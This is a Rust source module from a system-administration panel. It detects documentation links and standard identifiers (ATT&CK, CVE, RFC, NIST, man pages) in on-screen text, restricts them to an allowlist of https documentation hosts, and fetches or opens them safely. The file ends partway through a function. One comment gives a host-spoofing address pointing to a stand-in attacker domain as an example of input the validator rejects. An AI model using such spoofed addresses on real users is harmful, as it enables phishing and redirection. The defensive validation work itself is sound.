// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! References a person can open: the addresses a text names, and those behind the names every
//! administrator knows (an ATT&CK technique, a CVE, an RFC, a NIST publication, a manual page).
//!
//! | In the text | Opens |
//! |---|---|
//! | `https://docs.kernel.org/...` (a documentation site of [`HOSTS`]) | that page |
//! | `T1574.006` | the technique at attack.mitre.org |
//! | `CVE-2021-4034` | its record at cve.org |
//! | `RFC 3227` | the document at rfc-editor.org |
//! | `SP 800-86` | the publication at csrc.nist.gov |
//! | `sshd_config(5)` | the manual page (see [`man_url`]) |
//!
//! Only documentation sites are ever made clickable. The panel shows text an attacker can write
//! (log lines, command lines, unit files): an address in there must not turn into something a click
//! opens, nor may the machine under investigation fetch it. So an address that leads out of the place
//! it names (`/../`) is text, and a page that sends the reader elsewhere is followed only to another
//! documentation site, over https.
//!
//! An address that a text breaks over two rows leads to the whole of it from both; one that is cut
//! short, with nothing to say how it goes on, is text ([`on_screen`]).
//!
//! A click opens a box with the whole address, which can be read in the panel, copied, or opened in
//! the browser of the desktop the panel runs on ([`browser`]). The addresses on screen are also sent
//! as terminal hyperlinks (OSC 8, <https://gist.github.com/egmontkob/eb114294efbcd5adb1944c9f3cb5feda>),
//! so a terminal that knows them opens them itself, over SSH too ([`Overlay`]).

use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span};

use crate::sys::links::Link;
use crate::ui::*;

/// The sites whose addresses are references: documentation, standards, and the projects and vendors
/// the panel's own texts and repository catalog point to. A name covers itself and its subdomains.
pub const HOSTS: &[&str] = &[
    // the kernel, manual pages, systemd, the distributions
    "docs.kernel.org",
    "man7.org",
    "manpages.debian.org",
    "manpages.ubuntu.com",
    "man.archlinux.org",
    "wiki.archlinux.org",
    "freedesktop.org",
    "docs.fedoraproject.org",
    "fedoraproject.org",
    "docs.redhat.com",
    "access.redhat.com",
    "wiki.debian.org",
    "www.debian.org",
    "documentation.ubuntu.com",
    "help.ubuntu.com",
    "wiki.almalinux.org",
    "docs.rockylinux.org",
    "documentation.suse.com",
    "wiki.cachyos.org",
    "dnf.readthedocs.io",
    "dnf5.readthedocs.io",
    // standards and security
    "attack.mitre.org",
    "d3fend.mitre.org",
    "www.cve.org",
    "rfc-editor.org",
    "csrc.nist.gov",
    "nvlpubs.nist.gov",
    "pages.nist.gov",
    "cisa.gov",
    "cisecurity.org",
    "kspp.github.io",
    "fasterdata.es.net",
    // projects the panel configures
    "openssh.com",
    "man.openbsd.org",
    "nginx.org",
    "httpd.apache.org",
    "docs.haproxy.org",
    "www.postgresql.org",
    "mariadb.com",
    "dev.mysql.com",
    "redis.io",
    "docs.docker.com",
    "docs.podman.io",
    "kubernetes.io",
    "docs.flatpak.org",
    "docs.flathub.org",
    "flathub.org",
    "chrony-project.org",
    "firewalld.org",
    "www.samba.org",
    "sssd.io",
    "sleuthkit.org",
    "volatilityfoundation.org",
    "www.elastic.co",
    "grafana.com",
    "learn.netdata.cloud",
    "documentation.wazuh.com",
    "falco.org",
    "trivy.dev",
    "tailscale.com",
    "www.zabbix.com",
    "www.mongodb.com",
    "docs.gitlab.com",
    "docs.opensearch.org",
    "learn.microsoft.com",
    "code.visualstudio.com",
    "support.plex.tv",
    "elrepo.org",
    "rpmfusion.org",
    "linrunner.de",
    "maxmind.github.io",
    "db-ip.com",
];

/// NIST publications by number: the page of the current revision.
const NIST: &[(&str, &str)] = &[
    ("800-41", "https://csrc.nist.gov/pubs/sp/800/41/r1/final"),
    ("800-52", "https://csrc.nist.gov/pubs/sp/800/52/r2/final"),
    ("800-53", "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"),
    ("800-61", "https://csrc.nist.gov/pubs/sp/800/61/r3/final"),
    ("800-63B", "https://pages.nist.gov/800-63-4/sp800-63b.html"),
    ("800-86", "https://csrc.nist.gov/pubs/sp/800/86/final"),
    ("800-92", "https://csrc.nist.gov/pubs/sp/800/92/final"),
    ("800-123", "https://csrc.nist.gov/pubs/sp/800/123/final"),
    ("800-128", "https://csrc.nist.gov/pubs/sp/800/128/upd1/final"),
    ("800-150", "https://csrc.nist.gov/pubs/sp/800/150/final"),
    ("800-207", "https://csrc.nist.gov/pubs/sp/800/207/final"),
    ("800-218", "https://csrc.nist.gov/pubs/sp/800/218/final"),
];

/// At most this many references are listed for one text.
const MAX: usize = 24;

/// The host of an https address, lower-case; None for anything else, one with a user name before the
/// host (`https://docs.kernel.org@evil.example/`) or one with a port.
fn host(url: &str) -> Option<String> {
    let rest = url.strip_prefix("https://")?;
    let h = &rest[..rest.find(['/', '?', '#']).unwrap_or(rest.len())];
    (!h.is_empty() && h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')).then(|| h.to_ascii_lowercase())
}

/// The longest address taken for one; the longest of the panel's own has 155 characters.
const LONGEST: usize = 2048;

/// Whether `url` leads where its start says. A `..` in the path leads out of it, written out or as
/// %2e: curl and browsers take such parts out before they ask. A backslash is a slash to a browser,
/// and one with any other character than plain ASCII isn't an address until something encodes it.
fn plain(url: &str) -> bool {
    if url.len() > LONGEST {
        return false;
    }
    let path = url.split(['?', '#']).next().unwrap_or(url).to_ascii_lowercase().replace("%2e", ".").replace("%2f", "/").replace("%5c", "/");
    url.bytes().all(|b| b.is_ascii_graphic() && b != b'\\') && !path.split('/').any(|s| s == "." || s == "..")
}

/// Whether `url` is on a documentation site ([`HOSTS`]).
pub fn trusted(url: &str) -> bool {
    if !plain(url) {
        return false;
    }
    // the panel's own pages
    let own = |base: &str| url == base || url.strip_prefix(base).is_some_and(|r| r.starts_with('/'));
    host(url).is_some_and(|h| own(env!("CARGO_PKG_REPOSITORY").trim_end_matches('/')) || own(env!("CARGO_PKG_HOMEPAGE").trim_end_matches('/')) || HOSTS.iter().any(|s| h == *s || h.strip_suffix(s).is_some_and(|p| p.ends_with('.'))))
}

/// Where a manual page is readable: man7.org for what its Linux man-pages, OpenSSH and systemd
/// collection has, Arch's for pacman's own, Debian's for everything else (its address finds the
/// package by itself).
pub fn man_url(name: &str, section: &str) -> String {
    // pages the collections below lost with the program they describe
    match name {
        "apt-key" => return "https://manpages.debian.org/bookworm/apt/apt-key.8".into(),
        "pklocalauthority" => return "https://manpages.debian.org/bullseye/policykit-1/pklocalauthority.8".into(),
        _ => {}
    }
    let digit = &section[..1];
    let arch = ["pacman", "makepkg", "mkinitcpio", "alpm", "vercmp"].iter().any(|p| name.starts_with(p));
    let man7 = ["dnf", "rpm", "yum", "proc_", "systemd-coredump", "grubby", "traceroute"].iter().any(|p| name.starts_with(p));
    if arch {
        format!("https://man.archlinux.org/man/{name}.{section}")
    } else if man7 {
        format!("https://man7.org/linux/man-pages/man{digit}/{name}.{section}.html")
    } else {
        format!("https://manpages.debian.org/{name}.{section}")
    }
}

/// An address at the start of `s`: up to a character that can't be in one, without the punctuation
/// a sentence puts after it. One that goes on past [`LONGEST`] is given longer than that, as it is, and so
/// is no address: cut to size it would lead elsewhere. Anybody can write one (a program's argument, a line
/// in the log), and this runs for every cell of every frame, so nothing is looked at twice.
fn url_at(s: &str) -> &str {
    let ends = |c: char| c.is_whitespace() || c.is_control() || matches!(c, '"' | '\'' | '`' | '<' | '>' | '|' | '\\' | '^' | '{' | '}' | '…');
    let end: usize = s.chars().take(LONGEST + 1).take_while(|c| !ends(*c)).map(char::len_utf8).sum();
    let u = &s[..end];
    if end > LONGEST {
        return u;
    }
    // a closing bracket belongs to the address only when it opened in it
    let mut open = u.matches(')').count().saturating_sub(u.matches('(').count());
    let square = u.contains('[');
    let after = u.bytes().rev().take_while(|b| match b {
        b')' if open > 0 => {
            open -= 1;
            true
        }
        b']' => !square,
        b => b".,;:!?*".contains(b),
    });
    &u[..end - after.count()]
}

/// One word that stands for a document: its address and what it is.
fn named(word: &str) -> Option<(String, String)> {
    let digits = |s: &str, n: std::ops::RangeInclusive<usize>| n.contains(&s.len()) && s.bytes().all(|b| b.is_ascii_digit());
    // ATT&CK: T1574 or T1574.006
    if let Some(t) = word.strip_prefix('T') {
        let (id, sub) = t.split_once('.').map_or((t, None), |(a, b)| (a, Some(b)));
        if digits(id, 4..=4) && id.starts_with('1') && sub.is_none_or(|s| digits(s, 3..=3)) {
            return Some((format!("https://attack.mitre.org/techniques/{}/", word.replace('.', "/")), format!("ATT&CK technique {word}")));
        }
    }
    if let Some((y, n)) = word.strip_prefix("CVE-").and_then(|r| r.split_once('-'))
        && digits(y, 4..=4)
        && digits(n, 4..=7)
    {
        return Some((format!("https://www.cve.org/CVERecord?id={word}"), format!("the record of {word}")));
    }
    // a manual page: name(section)
    let (name, sect) = word.strip_suffix(')')?.split_once('(')?;
    let ok = name.len() > 1
        && name.starts_with(|c: char| c.is_ascii_alphabetic())
        // AC-17(2) is a NIST control
        && name.bytes().any(|b| b.is_ascii_lowercase())
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"._@+-".contains(&b))
        && matches!(sect.as_bytes(), [b'1'..=b'8'] | [b'1'..=b'8', b'a'..=b'z']);
    ok.then(|| (man_url(name, sect), format!("manual page {word}")))
}

/// The references in `text`, in the order they appear, each once. `names`: also what names stand
/// for (techniques, manual pages...); without it only addresses, for a file's own text, where
/// `range(5)` is code.
pub fn find(text: &str, names: bool) -> Vec<Link> {
    let mut out: Vec<Link> = Vec::new();
    let mut add = |path: String, note: String| {
        if out.len() < MAX && !out.iter().any(|l| l.path == path) {
            out.push(Link { path, note });
        }
    };
    for line in text.lines() {
        for (_, u) in in_line(line, usize::MAX) {
            add(u.to_string(), host(u).unwrap_or_default());
        }
        if !names {
            continue;
        }
        let words: Vec<&str> = line.split(|c: char| c.is_whitespace() || ",;:[]\"'`|/".contains(c)).map(|w| w.trim_end_matches(['.', '!', '?'])).filter(|w| !w.is_empty()).collect();
        for (i, w) in words.iter().enumerate() {
            // "(T1014)" and "(see sshd_config(5))": the sentence's brackets off, a page's kept
            let w = w.trim_start_matches('(');
            let w = if w.matches(')').count() > w.matches('(').count() { w.trim_end_matches(')') } else { w };
            let w = if w.contains('(') && !w.ends_with(')') { &format!("{w})") } else { w };
            if let Some((url, note)) = named(w) {
                add(url, note);
            }
            let next = words.get(i + 1).map(|n| n.trim_end_matches(')')).unwrap_or("");
            if w == "RFC" && (1..=5).contains(&next.len()) && next.bytes().all(|b| b.is_ascii_digit()) {
                add(format!("https://www.rfc-editor.org/rfc/rfc{next}"), format!("RFC {next}"));
            }
            if w == "SP"
                && let Some((n, url)) = NIST.iter().find(|(n, _)| *n == next)
            {
                add(url.to_string(), format!("NIST SP {n}"));
            }
        }
    }
    out
}

// ------------------------------------------------------------------------------- opening one

/// The desktop user whose browser can open a page: who started the panel (through sudo or not),
/// when that is a local graphical session. Never root's own: a browser doesn't belong to root.
/// (uid, its runtime directory.)
fn desktop() -> Option<(u32, String)> {
    // asked on every frame a reference is open: the session the panel runs in stays the same
    static SSH: std::sync::OnceLock<Option<String>> = std::sync::OnceLock::new();
    let env = |k: &str| std::env::var(k).ok().filter(|v| !v.is_empty());
    let ssh = SSH.get_or_init(|| crate::sys::sshkeys::ssh_connection().or_else(|| env("SSH_TTY")));
    let uid = if crate::util::is_root() { env("SUDO_UID").or_else(|| env("DOAS_UID"))?.parse().ok()? } else { crate::util::euid() };
    desktop_of(uid, ssh.as_deref(), &env, &|p| std::path::Path::new(p).exists())
}

/// [`desktop`] of the user `uid`. `ssh`: the SSH connection the panel is used through, which sudo
/// leaves out of the environment ([`crate::sys::sshkeys::ssh_connection`]). The person then sits at
/// another machine: a browser started here would open a page on this one's screen, before nobody.
fn desktop_of(uid: u32, ssh: Option<&str>, env: &dyn Fn(&str) -> Option<String>, there: &dyn Fn(&str) -> bool) -> Option<(u32, String)> {
    if uid == 0 || ssh.is_some() {
        return None;
    }
    let run = format!("/run/user/{uid}");
    let shown = env("DISPLAY").is_some() || env("WAYLAND_DISPLAY").is_some() || there(&format!("{run}/wayland-0"));
    shown.then_some((uid, run))
}

/// Whether [`browser`] can work here.
pub fn has_browser() -> bool {
    crate::util::which("xdg-open") && desktop().is_some()
}

/// Open `url` in the desktop user's browser, as that user.
pub fn browser(url: &str) -> Result<(), String> {
    use std::os::unix::process::CommandExt;
    if !trusted(url) {
        return Err(format!("{url} isn't a documentation address"));
    }
    let (uid, run) = desktop().ok_or("no local desktop session to open a browser in: copy the address, or read it here")?;
    let mut c = if crate::util::is_root() {
        // the user's own groups and environment, through setpriv: no shell sees the address
        let gid = std::env::var("SUDO_GID").ok().and_then(|g| g.parse::<u32>().ok()).unwrap_or(uid);
        let mut c = std::process::Command::new("setpriv");
        c.args(["--reuid", &uid.to_string(), "--regid", &gid.to_string(), "--init-groups", "--reset-env", "env"]);
        c.arg(format!("XDG_RUNTIME_DIR={run}")).arg(format!("DBUS_SESSION_BUS_ADDRESS=unix:path={run}/bus"));
        for k in ["DISPLAY", "XAUTHORITY", "WAYLAND_DISPLAY", "XDG_CURRENT_DESKTOP"] {
            if let Ok(v) = std::env::var(k) {
                c.arg(format!("{k}={v}"));
            }
        }
        if std::env::var_os("WAYLAND_DISPLAY").is_none() && std::path::Path::new(&run).join("wayland-0").exists() {
            c.arg("WAYLAND_DISPLAY=wayland-0");
        }
        c.arg("xdg-open");
        c
    } else {
        std::process::Command::new("xdg-open")
    };
    use std::process::Stdio;
    let mut child = c.arg(url).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).process_group(0).spawn().map_err(|e| format!("xdg-open: {}", crate::util::plain_io(&e.to_string())))?;
    // it hands the address over and ends; some browsers stay its child, so nobody waits for it here
    std::thread::spawn(move || child.wait());
    Ok(())
}

/// Whether [`read_here`] can work: it needs curl or wget.
pub fn can_read() -> bool {
    crate::util::which("curl") || crate::util::which("wget")
}

/// How long reading a page may take in all.
const PATIENCE: std::time::Duration = std::time::Duration::from_secs(25);

/// What a site answered.
enum Answer {
    /// The page.
    Page(String),
    /// It is at this other address.
    Moved(String),
}

/// Fetch `url` (a documentation site only, https all the way) and show it as text: the box's title
/// and lines. Runs on a background thread.
pub fn read_here(url: &str) -> Result<(String, Vec<Line<'static>>), String> {
    if !trusted(url) {
        return Err(format!("{url} isn't a documentation address"));
    }
    if url.ends_with(".pdf") {
        return Err("a PDF can't be shown here: open it in a browser, or copy the address".into());
    }
    let (page, frag) = url.split_once('#').map_or((url, ""), |(p, f)| (p, f));
    let html = follow(page, &if crate::util::which("curl") { curl } else { wget }).map_err(|why| format!("couldn't read {page}{}{why}", if why.is_empty() { "" } else { ": " }))?;
    let (title, mut lines) = page_lines(&html, frag);
    let head = Line::from(Span::styled(url.to_string(), fg(CYAN)));
    lines.splice(0..0, [head, Line::from("")]);
    Ok((if title.is_empty() { page.to_string() } else { title }, lines))
}

/// The page at `url`, through at most five redirects. Each is looked at before it is followed: what a
/// site leads to is a documentation address over https as well, or this machine doesn't ask for it.
fn follow(url: &str, ask: &dyn Fn(&str) -> Result<Answer, String>) -> Result<String, String> {
    let from = std::time::Instant::now();
    let mut at = url.to_string();
    for _ in 0..=5 {
        if from.elapsed() >= PATIENCE || crate::progress::cancelled() {
            return Err(format!("no page after {} seconds", from.elapsed().as_secs()));
        }
        match ask(&at)? {
            Answer::Page(p) => return Ok(p),
            Answer::Moved(to) if trusted(&to) => at = to,
            Answer::Moved(to) => return Err(format!("it leads on to {}, which isn't an https address on a documentation site", crate::util::ellipsize(&crate::util::sanitize(&to), 200))),
        }
    }
    Err("it leads from one address to the next, without a page".into())
}

/// curl's arguments for `url` alone: the page, then the address it leads to on a line of its own
/// (empty where it doesn't). --globoff: `[1-999]` in an address is no list of addresses.
fn curl_args(url: &str) -> [&str; 14] {
    ["curl", "-q", "-fsS", "--globoff", "--compressed", "--proto", "=https", "--max-time", "20", "--max-filesize", "8388608", "--write-out", "\n%{redirect_url}", url]
}

/// Ask for one page with curl, without following it anywhere.
fn curl(url: &str) -> Result<Answer, String> {
    let o = crate::util::run_timeout(&curl_args(url), PATIENCE);
    if !o.ok() {
        return Err(o.reason());
    }
    Ok(match o.out.rsplit_once('\n') {
        Some((_, to)) if !to.is_empty() => Answer::Moved(to.to_string()),
        Some((page, _)) => Answer::Page(page.to_string()),
        None => Answer::Page(o.out),
    })
}

/// Ask for one page with wget, where there is no curl. Its --https-only is about the links of a
/// recursive download and lets a redirect lead to plain http: it follows none, and says where to.
fn wget(url: &str) -> Result<Answer, String> {
    let o = crate::util::run_timeout(&["wget", "-O", "-", "-nv", "--server-response", "--max-redirect=0", "--timeout=20", "--tries=1", "--", url], PATIENCE);
    if o.ok() {
        return Ok(Answer::Page(o.out));
    }
    match location(&o.err, url) {
        Some(to) => Ok(Answer::Moved(to)),
        None => Err(o.reason()),
    }
}

/// Where the headers of an answer to `url` that is a redirect lead, as a whole address; None for any
/// other answer. A place given without its host is on the same one.
fn location(headers: &str, url: &str) -> Option<String> {
    let status = headers.lines().rev().map(str::trim).find(|l| l.starts_with("HTTP/"))?;
    if !status.split_whitespace().nth(1)?.starts_with('3') {
        return None;
    }
    let to = headers.lines().rev().map(str::trim).find_map(|l| l.split_once(':').filter(|(k, _)| k.eq_ignore_ascii_case("location")))?.1.trim();
    Some(match to.strip_prefix('/') {
        Some(rest) if rest.starts_with('/') => format!("https:{to}"),
        Some(_) => format!("https://{}{to}", host(url)?),
        None => to.to_string(),
    })
}

/// The character an HTML entity names (`amp`, `#8217`, `#x2019`), or None.
fn entity(e: &str) -> Option<char> {
    if let Some(n) = e.strip_prefix('#') {
        let v = n.strip_prefix(['x', 'X']).map_or_else(|| n.parse().ok(), |h| u32::from_str_radix(h, 16).ok())?;
        return char::from_u32(v);
    }
    Some(match e {
        "amp" => '&',
        "lt" => '<',
        "gt" => '>',
        "quot" => '"',
        "apos" => '\'',
        "nbsp" | "ensp" | "emsp" | "thinsp" => ' ',
        "ndash" | "mdash" | "minus" => '-',
        "lsquo" | "rsquo" => '\'',
        "ldquo" | "rdquo" => '"',
        "hellip" => '…',
        "bull" | "middot" => '·',
        "para" => '¶',
        "copy" => '©',
        "times" => '×',
        "rarr" => '→',
        "larr" => '←',
        "le" => '≤',
        "ge" => '≥',
        "shy" | "zwnj" => '\u{200b}',
        _ => return None,
    })
}

/// An HTML page as terminal lines, and its title: headings, paragraphs, lists, tables and
/// preformatted text; scripts, styles and navigation left out. `frag`: start at the element with this
/// id. Not a browser: the text of a documentation page, readable.
pub fn page_lines(html: &str, frag: &str) -> (String, Vec<Line<'static>>) {
    // what isn't text, and what a documentation site puts around it
    const SKIP: [&str; 12] = ["script", "style", "nav", "header", "footer", "aside", "form", "svg", "button", "select", "noscript", "head"];
    let title = html.find("<title").and_then(|i| html[i..].find('>').map(|j| i + j + 1)).and_then(|i| html[i..].find('<').map(|j| &html[i..i + j])).map(|t| crate::util::sanitize(&text_of(t)).split_whitespace().collect::<Vec<_>>().join(" ")).unwrap_or_default();
    // the element asked for, else the page's main part where it says which that is
    let id = |f: &str| [format!("id=\"{f}\""), format!("id={f}>"), format!("id='{f}'"), format!("name=\"{f}\"")].into_iter().find_map(|p| html.find(&p)).and_then(|i| html[..i].rfind('<'));
    let from = (!frag.is_empty()).then(|| id(frag)).flatten().or_else(|| ["<main", "role=\"main\"", "<article", "<body"].into_iter().find_map(|p| html.find(p)).and_then(|i| html[..=i].rfind('<'))).unwrap_or(0);
    let mut out: Vec<Line<'static>> = Vec::new();
    let mut cur = String::new();
    let (mut pre, mut head, mut skip, mut list) = (0usize, 0usize, None::<(String, usize)>, 0usize);
    let mut s = &html[from..];
    let flush = |cur: &mut String, out: &mut Vec<Line<'static>>, head: usize, pre: usize| {
        let t = cur.trim_end().to_string();
        cur.clear();
        if t.trim().is_empty() {
            return;
        }
        let t = crate::util::sanitize(&t);
        out.push(Line::from(Span::styled(t, if head > 0 { bold(PURPLE) } else if pre > 0 { fg(CYAN) } else { fg(FG) })));
    };
    let gap = |out: &mut Vec<Line<'static>>| {
        if out.last().is_some_and(|l| l.width() > 0) {
            out.push(Line::from(""));
        }
    };
    while !s.is_empty() && out.len() < 20_000 {
        let Some(i) = s.find('<') else {
            if skip.is_none() {
                push_text(&mut cur, s, pre > 0);
            }
            break;
        };
        if skip.is_none() {
            let t = &s[..i];
            if pre > 0 {
                let mut parts = t.split('\n').peekable();
                while let Some(p) = parts.next() {
                    cur.push_str(&text_of(p));
                    if parts.peek().is_some() {
                        if cur.trim().is_empty() {
                            cur.clear();
                            out.push(Line::from(""));
                        } else {
                            flush(&mut cur, &mut out, head, pre);
                        }
                    }
                }
            } else {
                push_text(&mut cur, t, false);
            }
        }
        s = &s[i..];
        if let Some(r) = s.strip_prefix("<!--") {
            s = r.find("-->").map_or("", |e| &r[e + 3..]);
            continue;
        }
        let Some(e) = s.find('>') else { break };
        let tag = &s[1..e];
        s = &s[e + 1..];
        let closing = tag.starts_with('/');
        let name: String = tag.trim_start_matches('/').chars().take_while(|c| c.is_ascii_alphanumeric()).collect::<String>().to_ascii_lowercase();
        if let Some((n, depth)) = &mut skip {
            if name == *n {
                if closing {
                    *depth -= 1;
                } else if !tag.ends_with('/') {
                    *depth += 1;
                }
                if *depth == 0 {
                    skip = None;
                }
            }
            continue;
        }
        // <header> inside the article can hold its title: only the page's own is left out
        if SKIP.contains(&name.as_str()) && !closing && !tag.ends_with('/') && !(name == "header" && out.is_empty()) {
            skip = Some((name, 1));
            continue;
        }
        match name.as_str() {
            "h1" | "h2" | "h3" | "h4" | "h5" | "h6" => {
                flush(&mut cur, &mut out, head, pre);
                if closing {
                    head = head.saturating_sub(1);
                } else {
                    gap(&mut out);
                    head += 1;
                }
            }
            "p" | "div" | "section" | "table" | "blockquote" | "dl" | "main" | "article" => {
                flush(&mut cur, &mut out, head, pre);
                if matches!(name.as_str(), "p" | "table" | "dl") {
                    gap(&mut out);
                }
            }
            "br" | "tr" | "dt" => flush(&mut cur, &mut out, head, pre),
            "dd" => {
                flush(&mut cur, &mut out, head, pre);
                if !closing {
                    cur.push_str("    ");
                }
            }
            "td" | "th" if closing => cur.push_str("   "),
            "ul" | "ol" => {
                flush(&mut cur, &mut out, head, pre);
                list = if closing { list.saturating_sub(1) } else { list + 1 };
            }
            "li" => {
                flush(&mut cur, &mut out, head, pre);
                if !closing {
                    cur.push_str(&"  ".repeat(list.clamp(1, 6)));
                    cur.push_str("• ");
                }
            }
            "pre" => {
                flush(&mut cur, &mut out, head, pre);
                pre = if closing { pre.saturating_sub(1) } else { pre + 1 };
                gap(&mut out);
            }
            _ => {}
        }
    }
    flush(&mut cur, &mut out, head, pre);
    while out.last().is_some_and(|l| l.width() == 0) {
        out.pop();
    }
    if out.is_empty() {
        out.push(Line::from(Span::styled("the page has no text to show here (it is built by scripts): open it in a browser", fg(YELLOW))));
    }
    (title, out)
}

/// `t` with its entities replaced.
fn text_of(t: &str) -> String {
    let mut out = String::with_capacity(t.len());
    let mut s = t;
    while let Some(i) = s.find('&') {
        out.push_str(&s[..i]);
        s = &s[i..];
        match s[1..].find(';').filter(|e| *e <= 8).and_then(|e| entity(&s[1..=e]).map(|c| (c, e))) {
            Some((c, e)) => {
                if c != '\u{200b}' {
                    out.push(c);
                }
                s = &s[e + 2..];
            }
            None => {
                out.push('&');
                s = &s[1..];
            }
        }
    }
    out.push_str(s);
    out
}

/// Add running text to `cur`: white space collapsed to one space, as HTML does.
fn push_text(cur: &mut String, t: &str, pre: bool) {
    let t = text_of(t);
    if pre {
        cur.push_str(&t);
        return;
    }
    for c in t.chars() {
        // the mark documentation sites put behind headings for linking to them
        if c == '¶' {
            continue;
        }
        if c.is_whitespace() {
            if !cur.is_empty() && !cur.ends_with(' ') {
                cur.push(' ');
            }
        } else {
            cur.push(c);
        }
    }
}

// ------------------------------------------------------------------------------- terminal hyperlinks

/// Whether the terminal gets hyperlinks: not the Linux console, a dumb terminal, or with
/// CTRLPANEL_LINKS=off. Others that don't know them ignore them.
pub fn hyperlinks() -> bool {
    let off = |v: &str| matches!(v.to_ascii_lowercase().as_str(), "off" | "0" | "no" | "false");
    !matches!(std::env::var("TERM").as_deref(), Ok("linux" | "dumb" | "vt100" | "vt220") | Err(_)) && !std::env::var("CTRLPANEL_LINKS").is_ok_and(|v| off(&v))
}

/// A documentation address on screen, or the part of one that is on one row: column, row, cells, and
/// the whole address.
pub type Shown = (u16, u16, u16, String);

/// The part of an address on one row of a text that was broken into rows.
struct Piece {
    x: u16,
    y: u16,
    text: String,
    url: String,
}

/// What the frame being drawn says about the addresses in it. The screen alone doesn't: an address
/// that ends at the edge of its pane may go on in the next row, or be cut there.
#[derive(Default)]
struct Drawn {
    /// Addresses in texts that were broken into rows, with the place of each part.
    pieces: Vec<Piece>,
    /// Whole addresses in texts that are cut where they don't fit (a table's cells).
    whole: Vec<String>,
    /// There are more of them than [`MOST`], which aren't known.
    more: bool,
}

thread_local! {
    static DRAWN: std::cell::RefCell<Drawn> = std::cell::RefCell::default();
}

/// Forget what the last frame said: the start of a new one.
pub fn new_frame() {
    DRAWN.with(|d| *d.borrow_mut() = Drawn::default());
}

/// The documentation addresses that start in the first `within` characters of a line of text, each with
/// the character it starts at.
pub fn in_line(line: &str, within: usize) -> Vec<(usize, &str)> {
    let (mut at, mut chars, mut out) = (0, 0, Vec::new());
    while let Some(i) = line[at..].find("https://").map(|i| at + i) {
        chars += line[at..i].chars().count();
        if chars >= within {
            break;
        }
        let u = url_at(&line[i..]);
        if trusted(u) {
            out.push((chars, u));
        }
        at = i + u.len().max(8);
        chars += line[i..at].chars().count();
    }
    out
}

/// No terminal has more columns: what starts further along in a cell isn't on screen.
const WIDEST: usize = 512;
/// How many addresses in the cells of one frame are kept to tell where one that is cut leads.
const MOST: usize = 256;

/// `text` is drawn in this frame, and may be cut where it doesn't fit.
pub fn drawn(text: &str) {
    if text.contains("https://") {
        DRAWN.with(|d| {
            let mut d = d.borrow_mut();
            if d.whole.len() < MOST {
                d.whole.extend(text.lines().take(1).flat_map(|l| in_line(l, WIDEST)).map(|(_, u)| u.to_string()));
            } else {
                d.more = true;
            }
        });
    }
}

/// `text`, a part of the address `url`, is drawn at column `x` of row `y` in this frame.
pub fn drawn_at(x: u16, y: u16, text: String, url: &str) {
    DRAWN.with(|d| d.borrow_mut().pieces.push(Piece { x, y, text, url: url.to_string() }));
}

/// The documentation addresses on screen, as escape sequences to write after a frame: ratatui draws
/// cells, and a cell can't carry a hyperlink, so the cells of each address are written once more,
/// inside one.
#[derive(Default)]
pub struct Overlay {
    /// What was written last: the same addresses in the same places aren't written again unless the
    /// frame around them was redrawn.
    last: String,
    /// The size it was written for: after a resize the whole screen is drawn anew.
    area: ratatui::layout::Rect,
}

impl Overlay {
    /// The sequences for the addresses `links` ([`on_screen`]) in `buf`, the frame as it was drawn.
    pub fn frame(&mut self, buf: &ratatui::buffer::Buffer, links: &[Shown]) -> String {
        let mut out = String::new();
        for (x, y, n, url) in links {
            out.push_str(&format!("\x1b[{};{}H\x1b]8;;{url}\x1b\\", y + 1, x + 1));
            let mut style: Option<Style> = None;
            for i in 0..*n {
                let Some(c) = buf.cell((x + i, *y)) else { break };
                let st = Style::new().fg(c.fg).bg(c.bg).add_modifier(c.modifier);
                if style != Some(st) {
                    out.push_str(&sgr(st));
                    style = Some(st);
                }
                out.push_str(c.symbol());
            }
            out.push_str("\x1b]8;;\x1b\\\x1b[0m");
        }
        if out == self.last && buf.area == self.area {
            return String::new();
        }
        self.last.clone_from(&out);
        self.area = buf.area;
        if out.is_empty() { out } else { format!("\x1b7{out}\x1b8") }
    }
}

/// Whether a character draws a border, a scrollbar or an arrow: none is ever part of an address.
fn is_frame(c: char) -> bool {
    matches!(c, '\u{2190}'..='\u{21ff}' | '\u{2500}'..='\u{25ff}')
}

/// The documentation addresses a frame shows, each leading to the whole address on every row it takes.
/// `known` are addresses it may show cut off (the open box's references). One that may be cut, and
/// that nothing says the rest of, is left as text.
pub fn on_screen(buf: &ratatui::buffer::Buffer, known: &[Link]) -> Vec<Shown> {
    DRAWN.with(|d| shown_in(buf, known, &d.borrow()))
}

/// [`on_screen`], with what was said about the frame.
fn shown_in(buf: &ratatui::buffer::Buffer, known: &[Link], drawn: &Drawn) -> Vec<Shown> {
    let a = buf.area;
    let mut v: Vec<Shown> = Vec::new();
    // the parts that are still there: a box may have been drawn over some
    for p in &drawn.pieces {
        let n = p.text.len() as u16;
        let there = p.y < a.y + a.height && p.x + n <= a.x + a.width && p.text.bytes().zip(p.x..).all(|(c, x)| buf[(x, p.y)].symbol().as_bytes() == [c]);
        if there {
            v.push((p.x, p.y, n, p.url.clone()));
        }
    }
    let parts = v.len();
    for y in a.y..a.y + a.height {
        // one char per cell, so a place in the text is a place on the row
        let row: Vec<char> = (a.x..a.x + a.width).map(|x| buf[(x, y)].symbol().chars().next().unwrap_or(' ')).collect();
        let mut x = 0;
        while x + 8 < row.len() {
            if row[x] != 'h' || row[x..x + 8].iter().collect::<String>() != "https://" {
                x += 1;
                continue;
            }
            let end = (x..row.len()).find(|i| row[*i].is_whitespace() || is_frame(row[*i])).unwrap_or(row.len());
            let at = a.x + x as u16;
            if v[..parts].iter().any(|(px, py, ..)| (*px, *py) == (at, y)) {
                x = end;
                continue;
            }
            let s: String = row[x..end].iter().collect();
            let shown = url_at(&s);
            // cut short with …, or as wide as its pane: a box's text ends three columns before its border
            let dots = s[shown.len()..].starts_with('…');
            let edge = row[end..].iter().position(|c| !c.is_whitespace()).map_or(row.len() - end <= 3, |i| i <= 3 && is_frame(row[end + i]));
            let all = || known.iter().map(|l| l.path.as_str()).chain(drawn.whole.iter().map(String::as_str));
            // what it may be the start of
            let start = if dots { shown } else { s.as_str() };
            let mut longer: Vec<&str> = all().filter(|p| p.len() > start.len() && p.starts_with(start)).collect();
